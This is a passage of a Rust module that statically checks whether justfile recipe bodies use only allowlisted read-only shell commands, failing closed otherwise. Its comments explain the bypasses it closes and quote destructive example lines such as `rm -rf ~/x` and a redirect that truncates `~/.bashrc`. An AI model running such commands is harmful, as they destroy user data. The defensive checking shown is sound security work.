//! Structural safe-proof for the six-class classifier (T5.1 HIGH
//! remediation, `P5_OPS_SUBSTRATES_SCHEMATICS_LL20260707.md` §2/§9).
//!
//! # Design law: invert the trust
//!
//! A safe tier ([`crate::classify::Class::Observe`],
//! [`crate::classify::Class::Quality`], [`crate::classify::Class::Ops`]) may
//! be assigned to a recipe ONLY once this module has proven, structurally,
//! that every non-informational line of its body resolves to a
//! conservatively-allowlisted, read/analysis-only command shape. A recipe's
//! own doc comment or name is never consulted here — text is never a proof
//! of the *action* a shell line actually takes (`classify`'s own module
//! docs: "never trust a self-declared safety claim"). Doc/name signals are
//! layered ONLY on top of an already-proven-safe body, to disambiguate
//! *which* of the three safe tiers it lands in — they can never grant
//! safety to a body this module cannot prove, and they can never revoke it
//! either.
//!
//! Any body line this module cannot resolve to an allowlisted shape makes
//! the WHOLE recipe fail the proof — the caller (`classify::own_signals`)
//! then classifies it [`crate::classify::Class::Unknown`], fail-closed: no
//! run path. This is deliberately conservative: many recipes that shell out
//! to an opaque external binary (`bin/factory-*`, `bin/loom-*`, `hb`,
//! `bash <script>`, a bare `python3 <script>.py`) CANNOT be proven safe from
//! the justfile text alone — this module cannot see what that binary does —
//! and are honestly reclassified `Unknown` rather than trusted by
//! convention. That is the point of the fix, not a bug in it.
//!
//! # What counts as a safe command shape
//!
//! Derived from the real, vendored 149-recipe fixture
//! (`tests/fixtures/outer-justfile-dump.json`) plus the finding's own
//! worked examples: `echo`/`printf`, `cat`/`batcat`, `ls`, `sort`, `head`,
//! `tail`, `wc`, `jq`, `rg`/`fd` in their read-only forms (no `--pre`/`-x`/
//! `--exec`), `atuin kv get` (never `set`/`delete`), `curl` proven positively
//! GET/HEAD-only-no-body ([`is_curl_safe`]: no non-GET/HEAD `-X`/`--request`
//! method in either attached or separated form, and no body/upload/form/json
//! flag in either form — never a denylist of "known-bad" substrings),
//! `sqlite3` proven positively `SELECT`-only ([`is_sqlite_select_safe`]: no
//! dot-command, no DML/DDL/PRAGMA keyword as a whole token, `SELECT` present
//! — same law), `python3 -m json.tool` (validate-only), the
//! `cargo {check,clippy,test,build,nextest}` quality/build subcommands, a
//! `just --dump`/`--list`/`--show`/`--summary`/`--evaluate`/`--variables`/
//! `--fmt --check` introspection call (restricted to
//! [`JUST_SAFE_INTROSPECTION_FLAGS`] — never a blanket `just --<anything>`)
//! or a `just <recipe>` call (deferred to that callee's own classification
//! via max-class inheritance, [`crate::classify::Classifier::resolve`]),
//! plain shell scaffolding that never itself invokes anything (`if`/`then`/
//! `else`/`elif`/`fi`/`for ... in ...`/`do`/`done`/`while`/`until`/
//! `case ... in`/`esac`/`break`/`continue`/`exit`/`return`/`set -...`/a
//! bracket test `[ ... ]`/`[[ ... ]]`/`command -v NAME`/`cd DIR`/an
//! `export`/plain variable assignment), and an
//! `env [-C DIR] [VAR=value ...] <command>` wrapper (itself neutral; the
//! wrapped command must still independently pass this same check).

use crate::dump::RecipeDump;

/// Returns `Ok(())` if every non-informational line of `recipe`'s body
/// resolves to an allowlisted safe command shape, or `Err(reason)`
/// describing the first line that could not be proven safe.
///
/// A recipe with a completely empty body (zero lines, not merely zero
/// *active* lines) never proves safe here — mirroring
/// `classify::all_informational_signal`'s own non-vacuous-on-empty-body law
/// — an empty body carries no evidence of anything, safe or otherwise.
pub(crate) fn body_is_structurally_safe(recipe: &RecipeDump) -> Result<(), String> {
    // Fail-closed on any unresolvable interpolation (LLBUG-001): a body line
    // carrying a `{{variable}}`/`just`-expression segment expands to a
    // command this static proof cannot see, so it can never be *proven*
    // safe. `literal_lines()` renders such a line as its literal fragments
    // only (dropping the interpolation), which would otherwise let e.g.
    // `RUN := "rm -rf ~/x"` / `warm: {{RUN}}` present an EMPTY line and slip
    // through to `Class::Observe` auto-run with no admission gate. Treat a
    // parameterized body as opaque -> Unknown, never auto-runnable.
    if recipe.is_parameterized_body() {
        return Err(
            "body contains an unresolvable interpolation ({{...}}); the command it expands to \
             cannot be statically proven safe (fail-closed)"
                .to_string(),
        );
    }
    let lines = recipe.literal_lines();
    if lines.is_empty() {
        return Err("body is empty: no structural evidence of safety".to_string());
    }
    for line in &lines {
        if crate::classify::is_informational_line(line) {
            continue;
        }
        if let Err(reason) = line_is_structurally_safe(line) {
            return Err(format!("body line '{}' cannot be structurally proven safe: {reason}", line.trim()));
        }
    }
    Ok(())
}

fn line_is_structurally_safe(line: &str) -> Result<(), String> {
    let mut s = line.trim();
    if let Some(rest) = s.strip_prefix('@') {
        s = rest.trim_start();
    }
    if s.is_empty() {
        return Ok(());
    }
    clause_group_is_safe(s)
}

/// Validates `text` as a group of top-level shell clauses: first extracts
/// and independently validates any `$(...)`/backtick command substitutions
/// (replacing them with a neutral placeholder so the outer split never has
/// to understand their internal punctuation), then splits the remainder on
/// `;`, `&&`, `||`, `;;`, and `|` at depth zero (outside quotes and any
/// `(`/`{` grouping), and requires every resulting clause to be safe.
fn clause_group_is_safe(text: &str) -> Result<(), String> {
    let replaced = extract_and_validate_substitutions(text)?;
    for raw_clause in split_top_level(&replaced) {
        let clause = raw_clause.trim();
        if clause.is_empty() {
            continue;
        }
        if let Some(inner) = strip_wrapping_group(clause) {
            clause_group_is_safe(inner)?;
            continue;
        }
        clause_is_safe(clause)?;
    }
    Ok(())
}

/// Scans `text` for `$(...)` and backtick command substitutions, validating
/// each recursively via [`clause_group_is_safe`] and replacing it with a
/// single neutral placeholder character (`X`) in the returned text. Quote
/// state (`'`/`"`) is tracked so a substitution marker inside a single-quoted
/// string (where shell performs no expansion at all) is never treated as a
/// substitution.
fn extract_and_validate_substitutions(text: &str) -> Result<String, String> {
    let bytes: Vec<char> = text.chars().collect();
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    while i < bytes.len() {
        let c = bytes[i];
        if c == '\\' && i + 1 < bytes.len() {
            out.push(c);
            out.push(bytes[i + 1]);
            i += 2;
            continue;
        }
        if in_single {
            out.push(c);
            if c == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if c == '\'' && !in_double {
            in_single = true;
            out.push(c);
            i += 1;
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            out.push(c);
            i += 1;
            continue;
        }
        if c == '$' && i + 1 < bytes.len() && bytes[i + 1] == '(' {
            let Some(end) = find_balanced(&bytes, i + 1, '(', ')') else {
                return Err("unbalanced '$(' command substitution".to_string());
            };
            let inner: String = bytes[i + 2..end].iter().collect();
            clause_group_is_safe(&inner)?;
            out.push('X');
            i = end + 1;
            continue;
        }
        if c == '`' {
            let Some(end_rel) = bytes[i + 1..].iter().position(|ch| *ch == '`') else {
                return Err("unbalanced backtick command substitution".to_string());
            };
            let end = i + 1 + end_rel;
            let inner: String = bytes[i + 1..end].iter().collect();
            clause_group_is_safe(&inner)?;
            out.push('X');
            i = end + 1;
            continue;
        }
        // Process substitution (`<(...)`/`>(...)`) -- T5.x HIGH remediation
        // (finding 1): `grep -f <(devenv restart svc) patterns.txt` spawns
        // `devenv restart svc` exactly like a `$(...)` command substitution
        // would, just wired to a named-pipe fd instead of stdout capture.
        // Validated with the identical recursive proof and neutralized to
        // the same placeholder, so neither direction can launder an
        // unproven command past this scan.
        if (c == '<' || c == '>') && i + 1 < bytes.len() && bytes[i + 1] == '(' {
            let Some(end) = find_balanced(&bytes, i + 1, '(', ')') else {
                return Err("unbalanced process substitution".to_string());
            };
            let inner: String = bytes[i + 2..end].iter().collect();
            clause_group_is_safe(&inner)?;
            out.push('X');
            i = end + 1;
            continue;
        }
        out.push(c);
        i += 1;
    }
    Ok(out)
}

/// Finds the index of the `close` char matching the `open` char already
/// consumed at `start` (i.e. `chars[start] == open`), tracking nesting depth
/// and basic quote state. Returns `None` if unbalanced.
fn find_balanced(chars: &[char], start: usize, open: char, close: char) -> Option<usize> {
    let mut depth = 0i32;
    let mut i = start;
    let mut in_single = false;
    let mut in_double = false;
    while i < chars.len() {
        let c = chars[i];
        if c == '\\' && i + 1 < chars.len() {
            i += 2;
            continue;
        }
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if c == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match c {
            '\'' => in_single = true,
            '"' => in_double = true,
            _ if c == open => depth += 1,
            _ if c == close => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

/// The bash control-flow keywords a grep/echo-informational line is allowed
/// to be prefixed with (`is_read_only_grep_or_echo_line`'s scaffolding
/// allowance) — a strict subset of [`clause_is_safe`]'s own keyword list,
/// since this checker only ever needs to see through `if grep ...; then
/// echo ...; fi`-shaped guard clauses, never actually execute anything.
const GREP_LINE_PREFIX_KEYWORDS: &[&str] = &["if", "elif", "while", "until", "then", "else", "do"];

/// Returns `true` if every top-level clause of `text` (already `@`-stripped)
/// reduces — after peeling any leading bash control-flow keyword — to pure
/// control-flow scaffolding, a comment, a bare `echo` invocation, or a bare
/// `grep` invocation.
///
/// This is the structural proof behind
/// [`crate::classify::is_informational_line`]'s grep rule: `grep` is
/// informational ONLY when it is the sole top-level command on the line —
/// never when a `|`/`;`/`&&`/`||`/`&` operator joins it to any other,
/// unproven command. `devenv restart svc | grep -q ok` splits (on `|`) into
/// the clauses `devenv restart svc` and `grep -q ok`; the first is neither
/// scaffolding nor `echo`/`grep`, so the WHOLE line correctly fails this
/// check and is never laundered through to "informational" merely because
/// the word "grep" appears somewhere on it.
pub(crate) fn is_read_only_grep_or_echo_line(text: &str) -> bool {
    // T5.x HIGH remediation (finding 1): route every informational clause
    // through the SAME substitution extraction+validation the general
    // structural safe-proof path (`clause_group_is_safe`) already uses,
    // before this function's own (deliberately narrower) per-clause proof
    // ever runs. Without this, a nested `$(...)`/backtick/`<(...)`/`>(...)`
    // substitution inside an `echo`/`grep` line was NEVER inspected at all
    // -- `echo "restarted: $(devenv restart svc)"` matched the bare `echo `
    // prefix and was waved through as pure display, even though a real,
    // unproven actuation rides inside the substitution. A substitution this
    // module cannot prove safe makes the WHOLE line unprovable as
    // informational -- fail closed, exactly like the general path.
    let Ok(replaced) = extract_and_validate_substitutions(text) else {
        return false;
    };
    for raw_clause in split_top_level(&replaced) {
        let clause = raw_clause.trim();
        if clause.is_empty() {
            continue;
        }
        if let Some(inner) = strip_wrapping_group(clause) {
            if !is_read_only_grep_or_echo_line(inner) {
                return false;
            }
            continue;
        }
        if !clause_is_read_only_grep_or_echo(clause) {
            return false;
        }
    }
    true
}

fn clause_is_read_only_grep_or_echo(clause: &str) -> bool {
    let clause = clause.trim();
    if clause.is_empty() || clause.starts_with('#') || BARE_CONTROL_CLAUSES.contains(&clause) {
        return true;
    }
    // LLBUG-017 (dual-path bypass): a clause carrying a real filesystem
    // write-redirection is NEVER informational, no matter how benign its head
    // looks. The `exit`/`for`/`case` early-returns below (and the `echo`/`grep`
    // clause at the tail) each waved `exit 0 > realfile` / `for x in y > realfile`
    // through as pure display -- so `is_informational_line` returned true and
    // `body_is_structurally_safe` SKIPPED the line entirely, never reaching the
    // general-path redirect guard in `clause_is_safe`. Hoisting the check above
    // every shape closes the second, weaker path this module explicitly forbids.
    // Placed AFTER the comment early-return so a `>` inside a `# ... > file`
    // comment is never mistaken for a redirection operator.
    if has_unsafe_write_redirect(clause) {
        return false;
    }
    if clause.starts_with("exit") && (clause == "exit" || clause.as_bytes()[4] == b' ') {
        return true;
    }
    for kw in GREP_LINE_PREFIX_KEYWORDS {
        if clause == *kw {
            return true;
        }
        if let Some(rest) = clause.strip_prefix(&format!("{kw} ")) {
            return clause_is_read_only_grep_or_echo(rest);
        }
    }
    for kw in ["for", "case"] {
        if clause == kw || clause.starts_with(&format!("{kw} ")) {
            return true;
        }
    }
    // T5.x LOW remediation: an `echo`/`grep` clause that carries a top-
    // level write-redirection to a real target (`echo x > realfile`) is
    // laundering a local write through the informational rule -- never
    // informational regardless of how safe-looking its head is.
    (clause == "echo" || clause.starts_with("echo ") || clause == "grep" || clause.starts_with("grep "))
        && !has_unsafe_write_redirect(clause)
}

/// Splits `text` into clauses on `;`, `&&`, `||`, `;;`, and `|` at depth
/// zero, tracking quote state and `(`/`{` nesting depth (both count toward
/// the same depth counter — this function only needs to know whether it is
/// nested, not which delimiter is open; [`strip_wrapping_group`] recovers
/// that distinction for a clause that turns out to be a single wrapped
/// group). A lone `&` (background operator, distinct from `&&`, and never a
/// `2>&1`/`&>file`-style redirection) is ALSO a clause boundary here — see
/// the inline comment further down in this function's body for why (the
/// "safe-looking head + backgrounded actuation" bypass class this closes).
///
/// This is the ONE stage/clause splitter every structural check in this
/// module funnels through — [`clause_group_is_safe`] (the general
/// structural safe-proof) and [`is_read_only_grep_or_echo_line`] (the
/// informational-line proof [`crate::classify::is_informational_line`]
/// defers to unconditionally) both call it, so an `echo`/`grep` prefix or
/// suffix can never launder an unproven sibling stage merely by riding
/// along on the same line (finding 1 remediation: no separate, weaker
/// substring-only fast path for either keyword — the previous
/// `has_top_level_background_operator` helper, retired here, duplicated
/// exactly this function's own background-`&` handling for a narrower,
/// `echo`-only caller).
fn split_top_level(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let mut clauses = Vec::new();
    let mut buf = String::new();
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut depth = 0i32;
    while i < chars.len() {
        let c = chars[i];
        if c == '\\' && i + 1 < chars.len() {
            buf.push(c);
            buf.push(chars[i + 1]);
            i += 2;
            continue;
        }
        if in_single {
            buf.push(c);
            if c == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            buf.push(c);
            if c == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if c == '\'' {
            in_single = true;
            buf.push(c);
            i += 1;
            continue;
        }
        if c == '"' {
            in_double = true;
            buf.push(c);
            i += 1;
            continue;
        }
        if c == '(' || c == '{' {
            depth += 1;
            buf.push(c);
            i += 1;
            continue;
        }
        if c == ')' || c == '}' {
            depth = (depth - 1).max(0);
            buf.push(c);
            i += 1;
            continue;
        }
        if depth == 0 {
            if chars[i..].starts_with(&['&', '&']) {
                clauses.push(std::mem::take(&mut buf));
                i += 2;
                continue;
            }
            if chars[i..].starts_with(&['|', '|']) {
                clauses.push(std::mem::take(&mut buf));
                i += 2;
                continue;
            }
            if chars[i..].starts_with(&[';', ';']) {
                clauses.push(std::mem::take(&mut buf));
                i += 2;
                continue;
            }
            if c == ';' || c == '|' {
                clauses.push(std::mem::take(&mut buf));
                i += 1;
                continue;
            }
            // A lone `&` (background operator, NOT the `&&` matched above)
            // is ALSO a clause boundary: bash lets an arbitrary further
            // command ride along after it, so each side must independently
            // prove safe (this is what closes the "safe-looking head +
            // backgrounded actuation" bypass class). Redirection forms that
            // use `&` adjacent to `>` (`2>&1`, `&>/dev/null`) are NOT
            // background operators and must never be split here.
            if c == '&' {
                let prev_is_redirect = buf.ends_with('>');
                let next_is_redirect = chars.get(i + 1) == Some(&'>');
                if !prev_is_redirect && !next_is_redirect {
                    clauses.push(std::mem::take(&mut buf));
                    i += 1;
                    continue;
                }
            }
        }
        buf.push(c);
        i += 1;
    }
    clauses.push(buf);
    clauses
}

/// If `clause` (already trimmed) is entirely one balanced `{ ... }` or
/// `( ... )` group, returns its inner text (still needing its own recursive
/// [`clause_group_is_safe`] check by the caller); otherwise `None`.
fn strip_wrapping_group(clause: &str) -> Option<&str> {
    let chars: Vec<char> = clause.chars().collect();
    if chars.is_empty() {
        return None;
    }
    let (open, close) = match chars[0] {
        '{' => ('{', '}'),
        '(' => ('(', ')'),
        _ => return None,
    };
    let end = find_balanced(&chars, 0, open, close)?;
    if end != chars.len() - 1 {
        return None;
    }
    // Map the char-index end back to a byte offset for slicing `clause`.
    let inner_start = clause.char_indices().nth(1).map_or(clause.len(), |(b, _)| b);
    let inner_end = clause
        .char_indices()
        .nth(end)
        .map_or(clause.len(), |(b, _)| b);
    Some(&clause[inner_start..inner_end])
}

/// The bare bash keywords that, alone on a clause, are pure control-flow
/// scaffolding and never themselves invoke anything.
const BARE_CONTROL_CLAUSES: &[&str] = &["then", "else", "fi", "done", "esac", "do", "in", "break", "continue"];

fn clause_is_safe(clause: &str) -> Result<(), String> {
    let clause = clause.trim();
    if clause.is_empty() || BARE_CONTROL_CLAUSES.contains(&clause) {
        return Ok(());
    }
    // Scan for a real filesystem write-redirection BEFORE any scaffolding
    // early-return (LLBUG-017): the `cd`/`set`/`exit`/`return`/`for`/`case`/
    // `if`/`command -v` shapes below all returned Ok without ever consulting
    // this, so `cd /var/tmp > ~/.bashrc` (a bash truncate riding a benign
    // head) classified Observe and auto-ran. A `>`/`>>` to any target that
    // is not an fd-dup or `/dev/null` fails the proof for EVERY clause shape.
    if has_unsafe_write_redirect(clause) {
        return Err("clause carries a write-redirection to a non-safe-sink target".to_string());
    }
    if clause.starts_with("exit") && (clause == "exit" || clause.as_bytes()[4] == b' ') {
        return Ok(());
    }
    if clause.starts_with("return") && (clause == "return" || clause.as_bytes()[6] == b' ') {
        return Ok(());
    }
    if clause.starts_with("set") && (clause == "set" || clause.as_bytes()[3] == b' ') {
        return Ok(());
    }
    // Keywords that may either stand alone (a bare "if" is never valid bash,
    // but the check is harmless) or prefix a command/test that must itself
    // still be validated: "do echo x", "then exit 1", "if [ -f x ]".
    for kw in ["if", "elif", "while", "until", "then", "else", "do"] {
        if clause == kw {
            return Ok(());
        }
        if let Some(rest) = clause.strip_prefix(&format!("{kw} ")) {
            return clause_is_safe(rest);
        }
    }
    for kw in ["for", "case"] {
        if clause == kw || clause.starts_with(&format!("{kw} ")) {
            // Declarative loop/case-selector clauses ("for X in Y", "case
            // $x in") never invoke a command themselves.
            return Ok(());
        }
    }
    if is_bracket_test(clause) {
        return Ok(());
    }
    if clause == "cd" || clause.starts_with("cd ") {
        return Ok(());
    }
    if is_export_clause(clause) {
        return Ok(());
    }
    if let Some(remainder) = strip_env_prefixes(clause) {
        return if remainder.is_empty() { Ok(()) } else { clause_is_safe(remainder) };
    }
    if clause.starts_with("command -v") || clause.starts_with("command -V") {
        return Ok(());
    }
    if let Some(rest) = strip_env_wrapper(clause) {
        return clause_is_safe(rest);
    }
    if is_just_invocation(clause) {
        return if has_unsafe_write_redirect(clause) {
            Err("just invocation carries a write-redirection to a non-safe-sink target".to_string())
        } else {
            Ok(())
        };
    }
    if matches_allowlisted_command(clause) {
        return if has_unsafe_write_redirect(clause) {
            Err("allowlisted command carries a write-redirection to a non-safe-sink target".to_string())
        } else {
            Ok(())
        };
    }
    Err("no allowlisted safe command shape matched".to_string())
}

/// Returns `true` if `clause` (already substitution-neutralized by
/// [`extract_and_validate_substitutions`] -- no unresolved `$(...)`/
/// backtick/`<(...)`/`>(...)` remain by this point) contains a `>`/`>>`
/// write-redirection operator whose target is neither an fd-duplication
/// (`>&2`, `&>&2`, ...) nor the safe `/dev/null` sink -- i.e. a real
/// filesystem write riding along on an otherwise-allowlisted command shape
/// (T5.x LOW remediation: `echo x > realfile` and `ls > realfile` must
/// never be waved through as informational/read-only merely because their
/// HEAD looks safe). Quote-aware: a `>` inside a quoted string is literal
/// text, never a redirection operator; this only ever REJECTS on a proven-
/// unsafe target, matching every other positive-proof check in this module.
fn has_unsafe_write_redirect(clause: &str) -> bool {
    let chars: Vec<char> = clause.chars().collect();
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    while i < chars.len() {
        let c = chars[i];
        if c == '\\' && i + 1 < chars.len() && !in_single {
            i += 2;
            continue;
        }
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if c == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if c == '\'' {
            in_single = true;
            i += 1;
            continue;
        }
        if c == '"' {
            in_double = true;
            i += 1;
            continue;
        }
        if c == '>' {
            let mut j = i + 1;
            if chars.get(j) == Some(&'>') {
                j += 1;
            }
            if chars.get(j) == Some(&'&') {
                // fd-to-fd duplication (`>&2`, `>>&2`, and `&>&2` since the
                // leading `&` before this `>` never changes what follows
                // it) -- never a filesystem write, so the digit/`&` this
                // `>` was itself preceded by is irrelevant here.
                i = j + 1;
                continue;
            }
            while chars.get(j).is_some_and(|w: &char| w.is_whitespace()) {
                j += 1;
            }
            let target_start = j;
            while chars.get(j).is_some_and(|t: &char| !t.is_whitespace() && *t != ';' && *t != '|' && *t != '&') {
                j += 1;
            }
            let target: String = chars[target_start..j].iter().collect();
            let target = target.trim_matches(|q: char| q == '\'' || q == '"');
            if target != "/dev/null" {
                return true;
            }
            i = j;
            continue;
        }
        i += 1;
    }
    false
}

fn is_bracket_test(clause: &str) -> bool {
    (clause.starts_with("[[") && clause.ends_with("]]")) || (clause.starts_with('[') && clause.ends_with(']'))
}

fn is_export_clause(clause: &str) -> bool {
    let Some(rest) = clause.strip_prefix("export ") else { return false };
    let rest = rest.trim_start();
    let name_end = rest.find(|c: char| !(c.is_ascii_alphanumeric() || c == '_')).unwrap_or(rest.len());
    name_end > 0
        && rest.as_bytes()[0].is_ascii_alphabetic()
        && (name_end == rest.len() || rest.as_bytes()[name_end] == b'=')
}

/// If `clause` starts with one-or-more `NAME=value` tokens (a bare
/// assignment or an inline env-prefixed command, e.g. `rc=0` or
/// `PYTHONDONTWRITEBYTECODE=1 python3 x.py`), returns the remaining text
/// after stripping every such prefix (empty if the clause was pure
/// assignment(s)). Returns `None` if `clause` does not start with an
/// assignment at all.
fn strip_env_prefixes(clause: &str) -> Option<&str> {
    let mut rest = clause;
    let mut stripped_any = false;
    while looks_like_assignment_start(rest) {
        let Some(eq) = rest.find('=') else { break };
        let value_len = value_token_len(&rest[eq + 1..]);
        rest = rest[eq + 1 + value_len..].trim_start();
        stripped_any = true;
    }
    if stripped_any {
        Some(rest)
    } else {
        None
    }
}

fn looks_like_assignment_start(text: &str) -> bool {
    let Some(eq) = text.find(|c: char| c == '=' || c.is_whitespace()) else { return false };
    text.as_bytes().get(eq).copied() == Some(b'=')
        && text[..eq].chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && text[..eq].chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Returns the length (in bytes, from `text`'s start) of one shell "value"
/// token: a single-quoted string, a double-quoted string, or a bare
/// whitespace-delimited word.
fn value_token_len(text: &str) -> usize {
    let bytes = text.as_bytes();
    if bytes.first() == Some(&b'\'') {
        return bytes[1..].iter().position(|b| *b == b'\'').map_or(text.len(), |p| p + 2);
    }
    if bytes.first() == Some(&b'"') {
        return bytes[1..].iter().position(|b| *b == b'"').map_or(text.len(), |p| p + 2);
    }
    text.find(char::is_whitespace).unwrap_or(text.len())
}

/// `env [-C DIR] [VAR=value ...] <command...>` — `env` itself never
/// actuates anything; it only adjusts the cwd/environment for the command
/// that follows, which must still independently pass [`clause_is_safe`].
fn strip_env_wrapper(clause: &str) -> Option<&str> {
    let mut rest = clause.strip_prefix("env")?;
    if !rest.is_empty() && !rest.starts_with(' ') {
        return None;
    }
    rest = rest.trim_start();
    loop {
        if let Some(after) = rest.strip_prefix("-C ") {
            let after = after.trim_start();
            let end = after.find(char::is_whitespace).unwrap_or(after.len());
            rest = after[end..].trim_start();
            continue;
        }
        if looks_like_assignment_start(rest) {
            let eq = rest.find('=').unwrap_or(0);
            let value_len = value_token_len(&rest[eq + 1..]);
            rest = rest[eq + 1 + value_len..].trim_start();
            continue;
        }
        break;
    }
    Some(rest)
}

/// The `just --<flag>` long-options that are genuinely TERMINAL,
/// print-and-exit introspection modes — passing any ONE of these (with no
/// trailing positional recipe token) makes `just` print information and
/// exit, never running a recipe (T5.x HIGH remediation, finding 2). `just`'s
/// own `--command`/`-c`, `--justfile`/`-f`, `--working-directory`/`-d`, and
/// `--set` flags let a caller supply an ARBITRARY shell command, an
/// arbitrary alternate justfile, or an arbitrary cwd — none of which
/// `extract_just_invocations`/`extract_callees` can see or resolve, so
/// neither a blanket `rest.starts_with("--")` certification nor an
/// allowlist that treats every `--flag` as equally terminal is safe.
/// `--choose` is deliberately excluded (it drops into an interactive
/// fuzzy-picker that then EXECUTES the chosen recipe — not read-only).
/// `--fmt` is terminal ONLY when paired with `--check` — see
/// [`is_just_introspection_safe`]'s `--fmt`/`--check` handling.
const JUST_TERMINAL_INTROSPECTION_FLAGS: &[&str] =
    &["--dump", "--list", "--show", "--summary", "--evaluate", "--variables", "--fmt"];

/// `just --<flag>` long-options that only ever MODIFY the OUTPUT of a
/// terminal mode above — never a print-and-exit mode on their own (T5.x
/// HIGH remediation, finding 2 completion). Live-verified against `just`
/// 1.51.0: `just --unsorted deploy` and `just --dump-format json deploy`
/// both EXECUTE the trailing `deploy` recipe — `--unsorted` and
/// `--dump-format` are modifiers of `--list`/`--dump`'s output, not
/// standalone read-only modes, and must never certify a clause safe by
/// themselves. `--check` is likewise a modifier: it only changes `--fmt`
/// from a write into a dry-run, and carries no terminal meaning alone.
const JUST_MODIFIER_INTROSPECTION_FLAGS: &[&str] = &["--unsorted", "--dump-format", "--check"];

/// The one modifier flag that consumes exactly one following bare value
/// token (its output-format name, e.g. `json`) when not given in the
/// `--dump-format=json` inline form — that value token must never be
/// mistaken for a trailing positional recipe name.
const JUST_FLAG_WITH_VALUE: &str = "--dump-format";

/// `just --dump ...` / `just --list ...` (introspection, restricted to
/// [`JUST_TERMINAL_INTROSPECTION_FLAGS`]/[`JUST_MODIFIER_INTROSPECTION_FLAGS`])
/// or `just <recipe> [args...]` (a recipe call, deferred to that callee's
/// own classification via
/// [`crate::classify::Classifier::resolve`]'s max-class inheritance — this
/// function only certifies that the CALL SITE itself invokes nothing beyond
/// `just`, not that the callee is safe).
fn is_just_invocation(clause: &str) -> bool {
    let Some(rest) = clause.strip_prefix("just") else { return false };
    if !rest.is_empty() && !rest.starts_with(' ') {
        return false;
    }
    let rest = rest.trim_start();
    if rest.is_empty() {
        return false;
    }
    if rest.starts_with("--") {
        return is_just_introspection_safe(rest);
    }
    let name_end = rest.find(char::is_whitespace).unwrap_or(rest.len());
    let name = &rest[..name_end];
    !name.is_empty() && name.chars().next().is_some_and(|c| c.is_ascii_alphanumeric())
}

/// Certifies a `just --...` flag string as read-only introspection ONLY if
/// (a) it contains at least one genuine TERMINAL print-and-exit flag
/// ([`JUST_TERMINAL_INTROSPECTION_FLAGS`]); (b) it carries NO trailing
/// positional recipe token; and (c) every OTHER token is an allowlisted
/// flag (terminal or [`JUST_MODIFIER_INTROSPECTION_FLAGS`]) or a value
/// consumed by [`JUST_FLAG_WITH_VALUE`] — an unrecognized flag (short or
/// long) OR a positional recipe token fails the WHOLE clause, fail-closed
/// (T5.x HIGH remediation, finding 2: the previous version silently
/// `continue`d past every non-`--` token, which is exactly how a trailing
/// recipe name — indistinguishable, at that point, from a flag's own value
/// argument — rode along unnoticed; `just --unsorted deploy` and `just
/// --dump-format json deploy` both certified "safe" and then executed
/// `deploy` for real). `--fmt` is additionally required to appear together
/// with `--check` in the same clause: `just --fmt` ALONE rewrites the
/// justfile on disk (a write), and only the `--fmt --check` combination is
/// a non-writing dry-run.
fn is_just_introspection_safe(rest: &str) -> bool {
    let mut saw_terminal = false;
    let mut saw_fmt = false;
    let mut saw_check = false;
    let mut expect_value = false;
    for tok in rest.split_whitespace() {
        if expect_value {
            // The single value token belonging to the immediately preceding
            // `JUST_FLAG_WITH_VALUE` flag (e.g. `json` after
            // `--dump-format`) -- consumed here, never independently
            // re-validated as a flag or mistaken for a positional recipe.
            expect_value = false;
            continue;
        }
        let flag_name = tok.split('=').next().unwrap_or(tok);
        let has_inline_value = tok.contains('=');
        if !flag_name.starts_with("--") {
            // Anything that is not a recognized `--flag` at this point is
            // either a short flag (`-c`) or a trailing POSITIONAL recipe
            // token (`deploy`) -- fail-closed either way; this crate cannot
            // tell them apart from the justfile text alone, and must never
            // guess safe.
            return false;
        }
        let is_terminal = JUST_TERMINAL_INTROSPECTION_FLAGS.contains(&flag_name);
        let is_modifier = JUST_MODIFIER_INTROSPECTION_FLAGS.contains(&flag_name);
        if !is_terminal && !is_modifier {
            return false;
        }
        // H2-residual remediation (HIGH, cross-family judge, fail-closed
        // discipline): an attached `flag=value` is only MODELED for
        // `JUST_FLAG_WITH_VALUE` (`--dump-format=json`). Any other flag
        // carrying an inline value (`--list=deploy`) is an unmodeled shape
        // this function has never reasoned about the semantics of — it must
        // never be certified safe merely because its bare flag name is
        // allowlisted. (`--list=deploy` most likely behaves as a read-only
        // `--list` in real `just`, but "most likely" is exactly the
        // unproven trust this classifier's design law forbids; fail closed
        // on any unmodeled flag/value shape.)
        if has_inline_value && flag_name != JUST_FLAG_WITH_VALUE {
            return false;
        }
        saw_terminal |= is_terminal;
        saw_fmt |= flag_name == "--fmt";
        saw_check |= flag_name == "--check";
        if flag_name == JUST_FLAG_WITH_VALUE && !has_inline_value {
            expect_value = true;
        }
    }
    if expect_value {
        // `--dump-format` with no value at all (`just --dump-format`) --
        // cannot prove what it would even consume; fail closed.
        return false;
    }
    let fmt_ok = !saw_fmt || saw_check;
    saw_terminal && fmt_ok
}

fn matches_allowlisted_command(clause: &str) -> bool {
    let lower = clause.to_lowercase();
    for head in ["echo", "printf", "cat", "batcat", "ls", "sort", "tail", "head", "wc", "jq", "true", "false"] {
        if clause == head || clause.starts_with(&format!("{head} ")) {
            return true;
        }
        let _ = &lower;
    }
    if is_fd_safe(clause, &lower) {
        return true;
    }
    if is_rg_safe(clause, &lower) {
        return true;
    }
    if clause.starts_with("atuin kv get") && (clause.len() == 12 || clause.as_bytes()[12] == b' ') {
        return true;
    }
    if is_curl_safe(clause) {
        return true;
    }
    if is_sqlite_select_safe(clause) {
        return true;
    }
    if is_json_tool_safe(clause) {
        return true;
    }
